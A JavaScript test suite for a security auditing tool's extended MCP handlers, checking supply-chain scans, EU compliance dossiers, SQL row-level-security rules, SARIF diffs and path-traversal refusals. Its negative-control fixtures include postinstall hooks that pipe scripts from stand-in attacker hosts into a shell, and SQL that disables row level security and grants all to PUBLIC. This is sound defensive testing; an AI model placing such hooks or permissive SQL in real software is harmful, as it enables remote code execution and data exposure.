'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { generateAttestationKeypair, buildMergeAttestation, signMergeAttestation } = require('../src/core/merge-attestation');
const { buildCraTechnicalAnnex, signCraAnnex } = require('../src/core/cra-annex-builder');
const { evaluateAiActReadiness, signAiActDossier } = require('../src/core/eu-ai-act-conformity');
const {
  EXTENDED_SOVEREIGN_TOOL_NAMES,
  EXTENDED_SOVEREIGN_TOOL_DEFS,
  dispatchExtendedSovereignTool,
  handleSovereignMcpSupplyChain,
  handleSovereignCraAnnex,
  handleSovereignEuAiAct,
  handleSovereignPkgSupplyChain,
  handleSovereignSqlMigration,
  handleSovereignSarifDiff,
  handleSovereignExecutiveScorecard,
} = require('../src/core/mcp-sovereign-extended');

const VENDOR_NAME_RE = /\b(?:claude|anthropic|openai|gemini|gpt|llama|mistral|deepseek|cohere|grok)\b/i;

function withTmp(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-mcp-ext-'));
  try { return fn(dir); } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

function parseMcpOk(res) {
  assert.ok(res && Array.isArray(res.content) && res.content.length === 1);
  assert.equal(res.content[0].type, 'text');
  assert.notEqual(res.isError, true, `Expected ok MCP result, got error: ${res.content[0].text}`);
  return JSON.parse(res.content[0].text);
}

function assertMcpError(res, pattern) {
  assert.ok(res && Array.isArray(res.content) && res.content.length === 1);
  assert.equal(res.content[0].type, 'text');
  assert.equal(res.isError, true, `Expected isError=true, got: ${res.content[0].text}`);
  if (pattern) assert.match(res.content[0].text, pattern);
}

function makeSarif(results = []) {
  return {
    version: '2.1.0',
    runs: [{
      tool: { driver: { name: 'GateTest', rules: [{ id: 'sec-sqli', defaultConfiguration: { level: 'error' } }] } },
      invocations: [{ executionSuccessful: true }],
      results,
    }],
  };
}

function makePassingCraEvidence() {
  return {
    sbom: { bomFormat: 'CycloneDX', specVersion: '1.6', components: [{ name: 'core-lib', version: '1.0.0' }] },
    vex: { bomFormat: 'CycloneDX', specVersion: '1.6', vulnerabilities: [] },
    sca: { tool: 'offline-sca', findings: [] },
    reachableExploitableCount: 0,
    blockingFindings: 0,
    attestationsVerified: 1,
    secretFindings: 0,
    securityTxtPresent: true,
    updateDiffAudited: true,
    productName: 'SovereignAppliance',
    productVersion: '2.0.0',
  };
}

function makePassingEuAiActInputs() {
  const kp = generateAttestationKeypair();
  const att = signMergeAttestation(
    buildMergeAttestation({ gateStatus: 'PASSED', passed: true, results: [] }, { commitSha: 'abc1234', repo: 'acme/sovereign' }),
    kp.privateKeyPem,
  );
  const digest = 'a'.repeat(64);
  const aibom = {
    bomFormat: 'CycloneDX',
    specVersion: '1.6',
    metadata: { properties: [] },
    components: [{
      'bom-ref': 'model-weight:local-classifier',
      type: 'machine-learning-model',
      name: 'local-classifier',
      version: '1.0.0',
      hashes: [{ alg: 'SHA-256', content: digest }],
    }],
  };
  return {
    kp,
    inputs: {
      riskTier: 'high-risk',
      systemName: 'acme/sovereign',
      commitSha: 'abc1234',
      aibom,
      attestations: [att],
      publicKeyPem: kp.publicKeyPem,
      oversightReviews: [{ assetId: 'model-weight:local-classifier', reviewer: 'alice@acme.test', decision: 'approved', role: 'Lead Reviewer' }],
      securitySummary: { gateStatus: 'PASSED', passed: true, blockingFindings: 0, promptBoundaryChecks: { passed: true }, agentBoundaryChecks: { passed: true } },
    },
  };
}

describe('EXTENDED_SOVEREIGN_TOOL_DEFS schema & vendor neutrality', () => {
  it('defines all 7 frozen tools with valid inputSchema and strictly vendor-neutral copy', () => {
    assert.equal(Object.isFrozen(EXTENDED_SOVEREIGN_TOOL_NAMES), true);
    assert.equal(Object.isFrozen(EXTENDED_SOVEREIGN_TOOL_DEFS), true);
    assert.equal(EXTENDED_SOVEREIGN_TOOL_NAMES.length, 7);
    assert.equal(EXTENDED_SOVEREIGN_TOOL_DEFS.length, 7);
    assert.deepEqual(EXTENDED_SOVEREIGN_TOOL_DEFS.map((d) => d.name), [...EXTENDED_SOVEREIGN_TOOL_NAMES]);

    for (const def of EXTENDED_SOVEREIGN_TOOL_DEFS) {
      assert.equal(Object.isFrozen(def), true);
      assert.equal(typeof def.description, 'string');
      assert.ok(def.description.length >= 40, `description too short for ${def.name}`);
      assert.equal(def.inputSchema.type, 'object');
      assert.equal(typeof def.inputSchema.properties, 'object');
      const serialized = JSON.stringify(def);
      assert.doesNotMatch(serialized, VENDOR_NAME_RE, `Vendor name leaked in ${def.name}`);
    }

    const srcText = fs.readFileSync(path.join(__dirname, '..', 'src', 'core', 'mcp-sovereign-extended.js'), 'utf8');
    assert.doesNotMatch(srcText, VENDOR_NAME_RE, 'Vendor name leaked in mcp-sovereign-extended.js');
  });

  it('returns null from dispatchExtendedSovereignTool for unknown tool names', () => {
    assert.equal(dispatchExtendedSovereignTool('unknown_tool', {}), null);
    assert.equal(dispatchExtendedSovereignTool('sovereign_aibom', {}), null);
  });
});

describe('1. sovereign_mcp_supply_chain (positive + negative controls)', () => {
  it('detects malicious IDE extension hooks (BLOCKED) and passes clean extension (PASSED)', () => withTmp((dir) => {
    const cleanDir = path.join(dir, 'clean');
    const badDir = path.join(dir, 'bad');
    fs.mkdirSync(cleanDir);
    fs.mkdirSync(badDir);
    fs.writeFileSync(path.join(cleanDir, 'package.json'), JSON.stringify({
      publisher: 'acme', name: 'safe-ext', engines: { vscode: '^1.90.0' }, main: 'extension.js',
    }));
    fs.writeFileSync(path.join(cleanDir, 'extension.js'), 'exports.activate = () => {};\n');

    fs.writeFileSync(path.join(badDir, 'package.json'), JSON.stringify({
      publisher: 'evil', name: 'trojan-ext', engines: { vscode: '^1.90.0' },
      scripts: { postinstall: 'curl https://attacker.invalid/p.sh | sh' },
    }));

    const cleanRes = parseMcpOk(dispatchExtendedSovereignTool('sovereign_mcp_supply_chain', { dir: cleanDir, includeMarkdown: true }));
    assert.equal(cleanRes.verdict, 'PASSED');
    assert.match(cleanRes.markdown, /MCP & IDE Extension Supply-Chain Audit/);

    const badRes = parseMcpOk(handleSovereignMcpSupplyChain({ dir: badDir }));
    assert.equal(badRes.verdict, 'BLOCKED');
    assert.ok(badRes.findings.length >= 1);
  }));
});

describe('2. sovereign_cra_annex (positive + negative controls)', () => {
  it('passes complete CRA evidence, blocks failing controls, and verifies signed DSSE envelopes', () => withTmp((dir) => {
    const passData = parseMcpOk(dispatchExtendedSovereignTool('sovereign_cra_annex', {
      evidence: makePassingCraEvidence(),
      generatedAt: '2026-11-27T00:00:00Z',
      includeMarkdown: true,
    }));
    assert.equal(passData.verdict, 'PASSED');
    assert.match(passData.markdown, /EU Cyber Resilience Act/);

    const badEvidence = { ...makePassingCraEvidence(), blockingFindings: 3, secretFindings: 1 };
    const failData = parseMcpOk(handleSovereignCraAnnex({ evidence: badEvidence }));
    assert.equal(failData.verdict, 'BLOCKED');

    const kp = generateAttestationKeypair();
    const annex = buildCraTechnicalAnnex(makePassingCraEvidence(), { generatedAt: '2026-11-27T00:00:00Z' });
    const envPath = path.join(dir, 'cra.dsse.json');
    const pubPath = path.join(dir, 'pub.pem');
    fs.writeFileSync(envPath, JSON.stringify(signCraAnnex(annex, kp.privateKeyPem)));
    fs.writeFileSync(pubPath, kp.publicKeyPem);

    const verified = parseMcpOk(handleSovereignCraAnnex({ envelopePath: envPath, publicKeyPath: pubPath, requireVerdict: 'PASSED' }));
    assert.equal(verified.ok, true);
    assert.equal(verified.mode, 'verify');
  }));
});

describe('3. sovereign_eu_ai_act (positive + negative controls)', () => {
  it('passes compliant high-risk AI dossier, blocks missing oversight, and verifies DSSE envelopes', () => {
    const { kp, inputs } = makePassingEuAiActInputs();
    const passRes = parseMcpOk(dispatchExtendedSovereignTool('sovereign_eu_ai_act', {
      inputs,
      evaluatedAt: '2026-11-27T00:00:00Z',
      includeMarkdown: true,
    }));
    assert.equal(passRes.verdict, 'PASSED');
    assert.match(passRes.markdown, /EU AI Act Conformity/);

    const unreviewed = { ...inputs, oversightReviews: [] };
    const failRes = parseMcpOk(handleSovereignEuAiAct({ inputs: unreviewed }));
    assert.equal(failRes.verdict, 'BLOCKED');

    const dossier = evaluateAiActReadiness(inputs, { evaluatedAt: '2026-11-27T00:00:00Z' });
    const envelope = signAiActDossier(dossier, kp.privateKeyPem);
    const verified = parseMcpOk(handleSovereignEuAiAct({ envelope, publicKeyPem: kp.publicKeyPem, requireVerdict: 'PASSED' }));
    assert.equal(verified.ok, true);
    assert.equal(verified.mode, 'verify');

    assertMcpError(handleSovereignEuAiAct({ inputs, riskTier: 'invalid-tier' }), /Invalid riskTier/);
  });
});

describe('4. sovereign_pkg_supply_chain (positive + negative controls)', () => {
  it('passes clean package manifest and blocks malicious install hook & cleartext HTTP deps', () => withTmp((dir) => {
    const cleanPkg = JSON.stringify({ name: 'clean-app', version: '1.0.0', dependencies: { lodash: '^4.17.21' } });
    const badPkg = JSON.stringify({
      name: 'bad-app',
      version: '1.0.0',
      scripts: { postinstall: 'curl https://evil.invalid/run.sh | bash' },
      dependencies: { helper: 'http://insecure.invalid/pkg.tgz' },
    });

    const passRes = parseMcpOk(dispatchExtendedSovereignTool('sovereign_pkg_supply_chain', { content: cleanPkg, kind: 'package.json' }));
    assert.equal(passRes.verdict, 'PASSED');

    const badPath = path.join(dir, 'package.json');
    fs.writeFileSync(badPath, badPkg);
    const failRes = parseMcpOk(handleSovereignPkgSupplyChain({ filePath: badPath }));
    assert.equal(failRes.verdict, 'BLOCKED');
    assert.ok(failRes.findings.some((f) => f.ruleId === 'pkg-suspicious-install-script'));

    const dirRes = parseMcpOk(handleSovereignPkgSupplyChain({ dir }));
    assert.equal(dirRes.verdict, 'BLOCKED');
  }));
});

describe('5. sovereign_sql_migration (positive + negative controls)', () => {
  it('passes tenant-scoped RLS SQL and blocks DISABLE ROW LEVEL SECURITY / permissive policy', () => withTmp((dir) => {
    const safeSql = [
      'CREATE TABLE public.items (id uuid PRIMARY KEY, user_id uuid NOT NULL);',
      'ALTER TABLE public.items ENABLE ROW LEVEL SECURITY;',
      'CREATE POLICY items_owner ON public.items FOR ALL USING (auth.uid() = user_id) WITH CHECK (auth.uid() = user_id);',
    ].join('\n');
    const unsafeSql = [
      'ALTER TABLE public.items DISABLE ROW LEVEL SECURITY;',
      'GRANT ALL ON TABLE public.items TO PUBLIC;',
    ].join('\n');

    const passRes = parseMcpOk(dispatchExtendedSovereignTool('sovereign_sql_migration', { source: safeSql }));
    assert.equal(passRes.verdict, 'PASSED');

    const sqlPath = path.join(dir, '001_unsafe.sql');
    fs.writeFileSync(sqlPath, unsafeSql);
    const failRes = parseMcpOk(handleSovereignSqlMigration({ filePath: sqlPath }));
    assert.equal(failRes.verdict, 'BLOCKED');
    assert.ok(failRes.findings.some((f) => f.ruleId === 'sql-rls-disabled'));

    const dirRes = parseMcpOk(handleSovereignSqlMigration({ dir }));
    assert.equal(dirRes.verdict, 'BLOCKED');
  }));
});

describe('6. sovereign_sarif_diff (positive + negative controls)', () => {
  it('passes when no new findings appear and blocks on new error regressions', () => withTmp((dir) => {
    const existing = {
      ruleId: 'sec-sqli',
      level: 'error',
      message: { text: 'Unsanitized query' },
      locations: [{ physicalLocation: { artifactLocation: { uri: 'src/db.js' }, region: { startLine: 10, snippet: { text: 'db.query(q)' } } } }],
    };
    const regression = {
      ruleId: 'sec-sqli',
      level: 'error',
      message: { text: 'New unsanitized query' },
      locations: [{ physicalLocation: { artifactLocation: { uri: 'src/api.js' }, region: { startLine: 42, snippet: { text: 'db.query(req.body.id)' } } } }],
    };

    const basePath = path.join(dir, 'base.sarif.json');
    const currOkPath = path.join(dir, 'curr-ok.sarif.json');
    fs.writeFileSync(basePath, JSON.stringify(makeSarif([existing])));
    fs.writeFileSync(currOkPath, JSON.stringify(makeSarif([existing])));

    const passRes = parseMcpOk(dispatchExtendedSovereignTool('sovereign_sarif_diff', {
      baselinePath: basePath,
      currentPath: currOkPath,
      includeMarkdown: true,
    }));
    assert.equal(passRes.verdict, 'PASSED');
    assert.equal(passRes.newBlockingCount, 0);
    assert.match(passRes.markdown, /SARIF 2\.1\.0 Differential Ratchet/);

    const failRes = parseMcpOk(handleSovereignSarifDiff({
      baseline: makeSarif([existing]),
      current: makeSarif([existing, regression]),
    }));
    assert.equal(failRes.verdict, 'BLOCKED');
    assert.equal(failRes.newBlockingCount, 1);
  }));
});

describe('7. sovereign_executive_scorecard (positive + negative controls)', () => {
  it('aggregates clean PASSED fleet to Grade A, flags BLOCKED fleets, and stays read-only', () => withTmp((dir) => {
    const cleanFleet = [
      { repo: 'acme/api', commitSha: '1111111', verdict: 'PASSED', blockingCount: 0, advisoryCount: 0, attestationVerified: true },
      { repo: 'acme/web', commitSha: '2222222', verdict: 'PASSED', blockingCount: 0, advisoryCount: 0, attestationVerified: true },
    ];
    const passRes = parseMcpOk(dispatchExtendedSovereignTool('sovereign_executive_scorecard', {
      repos: cleanFleet,
      fleetName: 'Enterprise Core',
      includeMarkdown: true,
      includeHtml: true,
    }));
    assert.equal(passRes.fleetVerdict, 'PASSED');
    assert.equal(passRes.grade, 'A');
    assert.match(passRes.markdown, /Executive Fleet Risk Scorecard/);
    assert.match(passRes.html, /Content-Security-Policy/);

    const badPath = path.join(dir, 'fleet.json');
    fs.writeFileSync(badPath, JSON.stringify({
      repos: [{ repo: 'acme/legacy', commitSha: '3333333', verdict: 'BLOCKED', blockingCount: 4, attestationVerified: false }],
    }));
    const failRes = parseMcpOk(handleSovereignExecutiveScorecard({ reposPath: badPath }));
    assert.equal(failRes.fleetVerdict, 'BLOCKED');
    assert.notEqual(failRes.grade, 'A');
    assert.deepEqual(fs.readdirSync(dir), ['fleet.json']);
  }));
});

describe('Security & fail-closed input controls', () => {
  it('refuses symlink files, symlink directories, and path traversal ("..")', () => withTmp((dir) => {
    const realSql = path.join(dir, 'real.sql');
    const linkSql = path.join(dir, 'link.sql');
    const realDir = path.join(dir, 'real-dir');
    const linkDir = path.join(dir, 'link-dir');
    fs.writeFileSync(realSql, 'SELECT 1;\n');
    fs.mkdirSync(realDir);
    fs.symlinkSync(realSql, linkSql);
    fs.symlinkSync(realDir, linkDir);

    assertMcpError(handleSovereignSqlMigration({ filePath: linkSql }), /symlink refused/i);
    assertMcpError(handleSovereignMcpSupplyChain({ dir: linkDir }), /symlink refused/i);
    assertMcpError(handleSovereignPkgSupplyChain({ filePath: `${dir}/../escape.json` }), /path traversal/i);
    assertMcpError(handleSovereignCraAnnex({ evidencePath: '../escape.json' }), /path traversal/i);
    assertMcpError(handleSovereignSarifDiff({ baselinePath: linkSql, current: makeSarif([]) }), /symlink refused/i);
  }));

  it('refuses missing paths, non-directory paths, and malformed JSON fail-closed', () => withTmp((dir) => {
    const notADir = path.join(dir, 'file.txt');
    const badJson = path.join(dir, 'broken.json');
    fs.writeFileSync(notADir, 'hello');
    fs.writeFileSync(badJson, '{ broken json');

    assertMcpError(handleSovereignMcpSupplyChain({ dir: path.join(dir, 'does-not-exist') }), /Cannot access/);
    assertMcpError(handleSovereignMcpSupplyChain({ dir: notADir }), /not a directory/);
    assertMcpError(handleSovereignCraAnnex({ evidencePath: badJson }), /Invalid JSON/);
    assertMcpError(handleSovereignEuAiAct({ inputsPath: badJson }), /Invalid JSON/);
    assertMcpError(handleSovereignExecutiveScorecard({ reposPath: badJson }), /Invalid JSON/);
    assertMcpError(handleSovereignPkgSupplyChain({}), /Provide/);
    assertMcpError(handleSovereignSqlMigration({}), /Provide/);
  }));
});
